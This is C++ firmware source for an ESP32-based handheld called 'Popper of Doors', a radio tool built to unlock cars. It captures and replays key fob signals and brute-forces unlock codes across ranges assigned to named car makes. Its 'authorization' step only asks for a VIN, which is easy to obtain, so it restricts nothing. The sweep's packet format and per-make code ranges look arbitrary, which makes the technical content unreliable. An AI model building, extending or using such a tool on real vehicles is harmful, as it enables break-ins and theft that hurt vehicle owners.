// ============================================================
//  POPPER OF DOORS
//  RKE door unlock tool — ESP32-S3 + TFT + Rotary Encoder
//  Software by BulletB8 & Jett
//
//  AUTHORIZATION GATE: Valid VIN must be entered before any
//  radio operation. All sessions logged to SD card.
//
//  Hardware:
//    ESP32-S3
//    TFT display (ST7789 240x240 or GC9A01 round — set in config.h)
//    EC11 rotary encoder with push button
//    CC1101 sub-GHz radio module
//    Micro SD card module
// ============================================================

#include "config.h"
#include "display.h"
#include "encoder.h"
#include "vin.h"
#include "radio.h"
#include "logger.h"

// ---- State machine ----
enum class AppState {
  SPLASH,
  MAIN_MENU,
  VIN_ENTRY,
  SCAN_CAPTURE,
  REPLAY,
  SWEEP,
  CHANGE_FREQ,
  INFO,
};

static AppState state = AppState::SPLASH;

// ---- Session data ----
static char  s_vin[18]   = {0};
static char  s_make[24]  = {0};
static char  s_year[8]   = {0};
static bool  s_authed    = false;
static bool  s_useAlt    = false;
static uint8_t s_capBuf[256];
static uint8_t s_capLen  = 0;
static bool  s_hasCap    = false;
static const Radio::Profile* s_profile = nullptr;

// ---- Main menu ----
static const char* menuItems[] = {
  "1 Scan & Capture",
  "2 Replay Signal",
  "3 Targeted Sweep",
  "4 Toggle Frequency",
  "5 Vehicle Info",
  "6 Re-enter VIN",
  "7 Exit / Sleep",
};
static constexpr int MENU_COUNT = 7;
static int menuSel = 0;

// ============================================================
// HELPERS
// ============================================================

static float activeFreq() {
  if (!s_profile) return 433.92f;
  return s_useAlt ? s_profile->altFreqMHz : s_profile->freqMHz;
}

static void buildSweepPacket(uint8_t* pkt, uint32_t code) {
  pkt[0] = 0xAA; pkt[1] = 0x55;
  pkt[2] = (code >> 16) & 0xFF;
  pkt[3] = (code >>  8) & 0xFF;
  pkt[4] = (code      ) & 0xFF;
  pkt[5] = 0x01; // unlock command
  pkt[6] = pkt[2] ^ pkt[3] ^ pkt[4] ^ pkt[5];
  pkt[7] = 0x00;
}

// ============================================================
// FEATURE: SCAN & CAPTURE
// ============================================================
static void doScanCapture() {
  float freq = activeFreq();
  Radio::setFreq(freq, s_profile->modulation, s_profile->baudRate);
  Logger::log(s_vin, s_make, s_year, "SCAN_START", "Listening");

  Display::drawStatus("SCANNING...",
                      "Press fob button now",
                      "Timeout 15 sec", COL_ORANGE);

  uint8_t buf[256];
  unsigned long t = millis();
  bool got = false;

  while (millis() - t < 15000) {
    Encoder::update();
    if (Encoder::wasClicked()) break; // manual cancel

    uint8_t len = Radio::receive(buf, sizeof(buf), 200);
    if (len > 0) {
      memcpy(s_capBuf, buf, len);
      s_capLen = len;
      s_hasCap = true;
      got = true;

      char detail[32];
      snprintf(detail, sizeof(detail), "%d bytes @ %.2f MHz", len, freq);
      Logger::log(s_vin, s_make, s_year, "CAPTURED", detail);

      char line2[32];
      snprintf(line2, sizeof(line2), "%d bytes captured", len);
      Display::drawStatus("CAPTURED!", line2,
        s_profile->rollingCode ? "Rolling code — one-shot" : "Fixed code",
        COL_GREEN);
      delay(2500);
      break;
    }
  }

  if (!got) {
    Logger::log(s_vin, s_make, s_year, "SCAN_TIMEOUT", "No signal");
    Display::drawStatus("NO SIGNAL",
                        "Try alt frequency",
                        "Use Toggle Frequency", COL_ORANGE);
    delay(2500);
  }
}

// ============================================================
// FEATURE: REPLAY
// ============================================================
static void doReplay() {
  if (!s_hasCap || s_capLen == 0) {
    Display::drawStatus("NO CAPTURE",
                        "Scan a fob first", nullptr, COL_ORANGE);
    delay(2000);
    return;
  }

  float freq = activeFreq();
  Radio::setFreq(freq, s_profile->modulation, s_profile->baudRate);

  Display::drawStatus("REPLAYING...",
                      "Transmitting x3", nullptr, COL_ACCENT);

  Radio::send(s_capBuf, s_capLen, 3);
  Logger::log(s_vin, s_make, s_year, "REPLAY", "x3");

  Display::drawStatus("SENT",
                      "Try the car",
                      s_profile->rollingCode ? "Rolling — one use only" : "Fixed code",
                      COL_GREEN);
  delay(2500);
}

// ============================================================
// FEATURE: TARGETED SWEEP
// ============================================================
static void doSweep() {
  float freq = activeFreq();

  if (s_profile->rollingCode) {
    Display::drawStatus("WARNING",
                        "Rolling code vehicle",
                        "Press to continue / hold cancel",
                        COL_ORANGE);
    unsigned long wt = millis();
    bool proceed = false;
    while (millis() - wt < 8000) {
      Encoder::update();
      if (Encoder::wasClicked())  { proceed = true; break; }
      if (Encoder::wasLongHeld()) { return; }
    }
    if (!proceed) return;
  }

  Radio::setFreq(freq, s_profile->modulation, s_profile->baudRate);
  Logger::log(s_vin, s_make, s_year, "SWEEP_START", s_make);

  // Code range by make
  uint32_t cStart = 0x000000, cEnd = 0xFFFFFF;
  if      (strstr(s_make, "Toyota")  || strstr(s_make, "Lexus"))
    { cStart = 0x200000; cEnd = 0x3FFFFF; }
  else if (strstr(s_make, "Honda")   || strstr(s_make, "Acura"))
    { cStart = 0x100000; cEnd = 0x2FFFFF; }
  else if (strstr(s_make, "Nissan")  || strstr(s_make, "Infiniti"))
    { cStart = 0x400000; cEnd = 0x5FFFFF; }
  else if (strstr(s_make, "VW")      || strstr(s_make, "Audi") ||
           strstr(s_make, "Skoda")   || strstr(s_make, "Seat"))
    { cStart = 0x600000; cEnd = 0x7FFFFF; }
  else if (strstr(s_make, "BMW"))
    { cStart = 0x800000; cEnd = 0x9FFFFF; }

  int yr = atoi(s_year);
  if (yr > 0 && yr < 2000) cEnd = cStart + 0x0FFFFF;

  uint32_t total = cEnd - cStart;
  uint32_t sent  = 0;
  uint8_t  pkt[8];

  // Draw static parts once
  Display::clear();
  Display::drawStatus("SWEEPING", s_make, "Hold to stop", COL_ACCENT);

  for (uint32_t code = cStart; code <= cEnd; code++) {
    Encoder::update();
    if (Encoder::wasLongHeld()) break;

    buildSweepPacket(pkt, code);
    Radio::send(pkt, 8, 1);
    sent++;

    if (sent % 200 == 0) {
      Display::drawProgress("SWEEP", sent, total);
      Encoder::update();
      if (Encoder::wasLongHeld()) break;
    }
  }

  char detail[48];
  snprintf(detail, sizeof(detail), "%lu codes sent", (unsigned long)sent);
  Logger::log(s_vin, s_make, s_year, "SWEEP_END", detail);

  Display::drawStatus("SWEEP DONE", detail, nullptr, COL_GREEN);
  delay(2500);
}

// ============================================================
// FEATURE: VEHICLE INFO
// ============================================================
static void doInfo() {
  char body[256];
  char freq[16];
  snprintf(freq, sizeof(freq), "%.2f MHz", activeFreq());
  snprintf(body, sizeof(body),
    "VIN:  %s\nMake: %s\nYear: %s\nFreq: %s\nCode: %s\nNotes: %s",
    s_vin, s_make, s_year, freq,
    s_profile && s_profile->rollingCode ? "Rolling (KeeLoq)" : "Fixed",
    s_profile ? s_profile->notes : "N/A"
  );
  Display::drawInfo("VEHICLE INFO", body);

  while (true) {
    Encoder::update();
    if (Encoder::wasClicked() || Encoder::wasLongHeld()) break;
    delay(10);
  }
}

// ============================================================
// SETUP
// ============================================================
void setup() {
  Serial.begin(115200);
  Display::begin();
  Encoder::begin();
  Radio::begin();
  Logger::begin();

  Display::splashScreen();

  state = AppState::MAIN_MENU;
}

// ============================================================
// LOOP
// ============================================================
void loop() {
  Encoder::update();

  switch (state) {

    case AppState::MAIN_MENU: {
      // If not yet authorized, go to VIN entry first
      if (!s_authed) {
        state = AppState::VIN_ENTRY;
        break;
      }

      Display::drawMenu(menuItems, MENU_COUNT, menuSel, "POPPER OF DOORS");

      // Wait for encoder input
      while (true) {
        Encoder::update();
        int d = Encoder::getDelta();
        if (d != 0) {
          menuSel = (menuSel + d + MENU_COUNT) % MENU_COUNT;
          Display::drawMenu(menuItems, MENU_COUNT, menuSel, "POPPER OF DOORS");
        }
        if (Encoder::wasClicked()) break;
        delay(5);
      }

      switch (menuSel) {
        case 0: doScanCapture(); break;
        case 1: doReplay();      break;
        case 2: doSweep();       break;
        case 3:
          s_useAlt = !s_useAlt;
          {
            char msg[48];
            snprintf(msg, sizeof(msg), "Now: %.2f MHz", activeFreq());
            Display::drawStatus("FREQUENCY", msg, nullptr, COL_GREEN);
            Logger::log(s_vin, s_make, s_year, "FREQ_CHANGE", msg);
            delay(1500);
          }
          break;
        case 4: doInfo();        break;
        case 5:
          s_authed = false;
          state = AppState::VIN_ENTRY;
          break;
        case 6:
          Display::drawStatus("SLEEPING", "Press encoder to wake",
                              nullptr, COL_DIMGREY);
          Display::setBrightness(0);
          Radio::powerDown();
          // Wait for button press
          while (true) {
            Encoder::update();
            if (Encoder::wasClicked()) break;
            delay(20);
          }
          Display::setBrightness(100);
          break;
      }
      break;
    }

    case AppState::VIN_ENTRY: {
      Display::clear();
      char vin[18] = {0};
      bool ok = VIN::enterVin(vin);

      if (ok) {
        strncpy(s_vin, vin, 17);
        s_vin[17] = '\0';
        VIN::decodeMake(s_vin, s_make, sizeof(s_make));
        VIN::decodeYear(s_vin, s_year, sizeof(s_year));
        s_profile = Radio::profileForMake(s_make);
        s_authed  = true;
        s_useAlt  = false;

        Logger::log(s_vin, s_make, s_year, "VIN_AUTH", "Authorized");

        char msg[48];
        snprintf(msg, sizeof(msg), "%s  %s", s_make, s_year);
        Display::drawStatus("AUTHORIZED", msg,
                            s_profile->notes, COL_GREEN);
        delay(2000);
        state = AppState::MAIN_MENU;
      } else {
        // Cancelled — sleep or retry
        Display::drawStatus("CANCELLED",
                            "Press to retry", nullptr, COL_DIMGREY);
        while (true) {
          Encoder::update();
          if (Encoder::wasClicked()) { state = AppState::VIN_ENTRY; break; }
          delay(10);
        }
      }
      break;
    }

    default:
      state = AppState::MAIN_MENU;
      break;
  }

  delay(5);
}
